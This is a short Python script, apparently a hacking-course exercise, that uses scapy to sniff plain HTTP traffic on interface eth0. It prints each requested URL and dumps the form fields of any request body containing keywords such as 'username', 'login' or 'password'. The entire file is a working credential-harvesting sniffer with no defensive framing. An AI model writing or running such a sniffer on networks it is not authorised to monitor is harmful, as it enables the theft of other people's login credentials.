#!/usr/bin/env python3

import scapy.all as scapy
from scapy.layers import http

def sniff(interface):
    scapy.sniff(iface=interface, store=False, prn=sniffing_packets, filter="port 80")



def get_url(packet):
    host = packet[http.HTTPRequest].Host.decode("utf-8", errors="ignore")
    path = packet[http.HTTPRequest].Path.decode("utf-8", errors="ignore")
    return host + path



def sniffing_packets(packet):
    if packet.haslayer(http.HTTPRequest):
        if packet.haslayer(scapy.Raw):
            url = get_url(packet)
            print("URL: " + str(url))
            load = packet[scapy.Raw].load.decode("utf-8", errors="ignore")
            keywords = ["username", "user", "login", "password", "pass"]
            for keyword in keywords:
                if keyword in load:
                    for field in load.split("&"):
                        print(field)
                    break


sniff("eth0")

#EXTRACTING URLS TERAZ
